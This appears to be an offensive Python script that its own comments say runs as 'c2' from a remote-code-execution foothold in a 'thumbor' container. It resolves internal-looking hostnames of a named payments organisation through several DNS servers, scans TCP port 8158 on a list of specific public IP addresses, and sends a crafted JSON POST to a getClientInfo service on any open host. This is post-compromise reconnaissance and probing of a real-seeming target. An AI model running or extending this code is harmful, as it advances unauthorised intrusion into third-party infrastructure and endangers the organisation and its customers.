#!/usr/bin/env python3
# i31739 c2: from thumbor.wb RCE container - DNS + TCP 8158 probes for SVS SOA gateway
import socket, struct, time

def _qname(name):
    return b''.join(bytes([len(x)]) + x.encode() for x in name.strip('.').split('.')) + b'\x00'

def _skip(d, off):
    while True:
        l = d[off]
        if l == 0:
            return off + 1
        if l & 0xC0 == 0xC0:
            return off + 2
        off += l + 1

def dnsq(server, name, qtype=1, timeout=4):
    pkt = struct.pack('>HHHHHH', 0x3179, 0x0100, 1, 0, 0, 0) + _qname(name) + struct.pack('>HH', qtype, 1)
    s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM); s.settimeout(timeout)
    try:
        s.sendto(pkt, (server, 53))
        d, _ = s.recvfrom(4096)
        flags = struct.unpack('>H', d[2:4])[0]; rcode = flags & 0xF
        qd, an, ns = struct.unpack('>HHH', d[4:10])
        off = 12
        for _ in range(qd): off = _skip(d, off) + 4
        out = []
        for _ in range(an):
            off = _skip(d, off)
            t, cl, ttl, rl = struct.unpack('>HHIH', d[off:off+10]); off += 10
            rdata = d[off:off+rl]; off += rl
            if t == 1 and rl == 4: out.append('A=%d.%d.%d.%d' % tuple(rdata))
            elif t == 5: out.append('CNAME(ttl=%d)' % ttl)
            elif t == 16: out.append('TXT')
            elif t == 6: out.append('SOA')
            else: out.append('T%d' % t)
        return 'rc=%d an=%d ns=%d %s' % (rcode, an, ns, ','.join(out)[:200])
    except Exception as e:
        return 'ERR %r' % (e,)
    finally:
        s.close()

NAMES = ['p1vlhaproxy.ad.storedvalue.us', 'ad.storedvalue.us',
         'p1vlhaproxy.ad.storedvalue.com', 'p1vlhaproxy.storedvalue.com',
         'p1vlhaproxy.storedvalue.us']
for sv in ('10.32.0.2', '127.0.0.11', '1.1.1.1'):
    for n in NAMES:
        print('DNS|%s|%s|%s' % (sv, n, dnsq(sv, n)), flush=True)

# getaddrinfo for all names
for n in NAMES:
    try:
        print('GAI|%s|%s' % (n, sorted(set(a[4][0] for a in socket.getaddrinfo(n, 8158)))))
    except Exception as e:
        print('GAI|%s|ERR %s' % (n, str(e)[:60]))

# TCP 8158 on SVS public host IPs (from fact 27806)
IPS = ['65.82.130.107', '65.82.130.131', '65.82.130.132', '65.82.130.221',
       '65.82.130.222', '65.82.130.73', '65.82.130.108', '65.82.130.38']
for ip in IPS:
    s = socket.socket(); s.settimeout(4); t0 = time.time()
    r = s.connect_ex((ip, 8158)); s.close()
    print('TCP8158|%s|r=%d|%.2fs' % (ip, r, time.time()-t0), flush=True)

# if any 8158 open, try raw HTTP
for ip in IPS:
    s = socket.socket(); s.settimeout(4)
    if s.connect_ex((ip, 8158)) != 0:
        s.close(); continue
    body = b'{"messageKey":"aaaaa","sourceIp":"1.2.3.4"}'
    try:
        s.settimeout(5)
        s.sendall(b'POST /wbi/service/wbi/getClientInfo HTTP/1.1\r\nHost: p1vlhaproxy.ad.storedvalue.us\r\nContent-Type: application/json\r\nContent-Length: ' + str(len(body)).encode() + b'\r\nConnection: close\r\n\r\n' + body)
        d = b''
        while len(d) < 4096:
            x = s.recv(2048)
            if not x: break
            d += x
        print('HTTP8158|%s|%s' % (ip, d[:400].decode('latin1').replace('\r', ' ').replace('\n', ' ')))
    except Exception as e:
        print('HTTP8158|%s|ERR %r' % (ip, e))
    s.close()

# also TCP 80/443 baseline on wbiprod
for p in (80, 443):
    s = socket.socket(); s.settimeout(4); r = s.connect_ex(('65.82.130.107', p)); s.close()
    print('BASE|65.82.130.107|p%d|r=%d' % (p, r))
